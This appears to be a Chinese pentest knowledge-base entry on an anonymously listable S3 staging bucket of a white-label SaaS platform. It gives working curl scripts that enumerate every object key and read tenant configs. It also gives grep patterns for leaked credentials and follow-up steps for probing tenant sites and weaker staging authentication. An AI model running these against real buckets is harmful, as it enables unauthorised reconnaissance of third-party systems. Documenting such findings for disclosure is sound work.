# 白标平台 S3 homolog 桶：匿名 ListObjectsV2 + 逐对象 ACL 只读品牌配置

## 目标形态（已脱敏）
- 桶：`<bucket>`（`<region>`，本例 sa-east-1），白标 SaaS 平台的 API/静态资源桶
- 端点：`https://<bucket>.s3.<region>.amazonaws.com/`（virtual-hosted style，无 CloudFront 前置也可直连）
- 根因：ListBucket 对匿名放开（bucket policy / ACL 允许 `s3:ListBucket`），但 GetObject 未整桶放开，按对象 ACL 决定
- 影响面：**对象名全量可枚举**（本例 2552 个唯一 key）+ 品牌配置类对象匿名可读；敏感对象 403；无凭据

## 复现（零凭据，curl 必须 --noproxy '*'）

```bash
B=https://<bucket>.s3.<region>.amazonaws.com

# 1) 定性：匿名 ListBucket
curl -s --noproxy '*' -o p0.xml -w '%{http_code} %{size_download}\n' \
  "$B/?list-type=2&max-keys=5"
head -c 200 p0.xml
# 200 + <ListBucketResult><Name><bucket></Name>...  ⇒ 成立

# 2) 翻页取全量（3 页 × 1000 得到 2552 个唯一 key）
T=""
while :; do
  curl -s --noproxy '*' -o pg.xml \
    "$B/?list-type=2&max-keys=1000${T:+&continuation-token=$T}"
  grep -o '<Key>[^<]*' pg.xml | sed 's/<Key>//' >> all_keys.txt
  T=$(grep -o '<NextContinuationToken>[^<]*' pg.xml | sed 's/.*>//' | head -1)
  grep -q '<IsTruncated>true' pg.xml || break
  sleep 1
done
sort -u all_keys.txt | wc -l        # 2552
cut -d/ -f1 all_keys.txt | sort | uniq -c | sort -rn
# 实测顶层分布：white-label 1897 / bolsa-facil 446 / banners 77 /
#               customer-picture 31 / shared 30 / ios_ipa 5 / churn 3 / documentos 3

# 3) 白标租户主配置：逐对象匿名可读（_prd / _hml / _dev 三套环境并存）
curl -s --noproxy '*' -w '\n[%{http_code} %{size_download}]\n' \
  "$B/white-label/_prd/<tenant>.json"
# 200, 261B —— 内容仅品牌资产，无凭据：
# {"images":{"logo":"white-label/_prd/images/<tenant>/logo.png",
#            "icone":"white-label/_prd/images/<tenant>/logo-ico-<tenant>.png",
#            "background":""},
#  "colors":{"primary":"#013d45","secondary":"#6980a2"}}

# 4) 对照：敏感对象仍被拒（决定定级，别夸大）
curl -s --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' "$B/Cadastros.json.json"
# 403 263B  <Error><Code>AccessDenied</Code>
curl -s --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' "$B/churn/lista-clientes-churn.csv"
# 403 263B

# 5) 其他同样匿名可读的静态面
curl -s --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' "$B/shared/custos-tarifas_bkp_<date>.json"   # 200 23855B 费率备份
curl -s --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' "$B/video_tutor.json"                        # 200 10353B
curl -s --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' "$B/banners/banner.json"                      # 200 541B（内含内部 API/站点域名，可做 recon 扩散）

# 6) 判断是不是"整桶全开"：随便挑敏感 key
```
**关键对照**：同一个平台的主桶 `<bucket-prod>` 上同路径 `white-label/_prd/<tenant>.json` 返回 **403**，而 homolog 桶返回 **200** —— 说明差异来自桶策略/对象 ACL 配置，不是设计上的公开资源。

## 判据表
| 现象 | 结论 | 定级 |
|---|---|---|
| `/?list-type=2` → 200 `<ListBucketResult>` | 匿名 ListBucket 成立，全部 key 名泄露 | 至少 low |
| list 内有 172 `_prd` / 195 `_hml` / 1 `_dev` 同构租户 JSON | 白标多租户平台，租户清单 = 横向地图 | medium |
| 品牌 JSON 200、`Cadastros*`/`churn*` 403 | **逐对象 ACL**：枚举全开 + 读权限按对象 | low |
| 任意 key 都 200 | 升级为整桶 AllUsers READ（kb 1324） | high |
| PUT `/probe-<rand>.txt` → 403 AccessDenied | 只读，禁止写"可植入/可投毒" | — |

## 泄露了什么、没泄露什么
- **泄露**：完整对象名清单；白标租户名（`_prd`/`_hml`/`_dev` 各环境）；各租户 logo/配色；费率表备份；banner 配置（含内部 API 与站点域名 → recon 线索）；iOS 分发 plist 引用路径。
- **未泄露**：`Cadastros.json.json`（注册数据）、`churn/lista-clientes-churn.csv`（流失客户名单）均 403；全桶 key 名 grep `env|yaml|properties|.pem|swagger|openapi|config|secret|token` **0 命中**；已下载对象 grep `AKIA|aws_secret|client_secret|api_key|senha|token|内网 IP` **无命中**。
- 因此**不要**把本条目写成"客户数据泄露"——按"信息泄露 / 桶策略配置错误（只读枚举）"报，severity low。

## 失败与常见误判
- 200 但回 HTML/代理拦截页 → 没加 `--noproxy '*'`，或出口被 CDN 改写（本类第一误报源）。
- `?list-type=2` 403 但对象可读 → 策略只给 GetObject；从首页/JS/robots 捞 key 路径做对象级验证（kb id 504）。
- `?acl` 有 AllUsers 也不能直接推断"整桶可读"——本例必须逐对象 GET 才能判定读边界。
- 列举里有 404 的 key → 删除标记或大小写差异，与权限无关。
- 前缀里的图片目录（`customer-picture/`、`banners/`）抽样多为缩略图，不要断言 PII。

## 后续动作（这类桶拿到后怎么用）
1. 用租户名清单去撞平台前端（`<tenant>.<platform-domain>`）、API 环境（`_hml` ≠ `_prd` 的鉴权差异、homolog 常更弱）。
2. `banners/*.json`、`video_tutor.json` 里常含内部 API 域名/homolog 域名 → 直接扩面。
3. 对每个 200 的 JSON 做一次凭据 grep；对 403 的对象记录为"存在但不可读"（它的**存在性**本身也是情报）。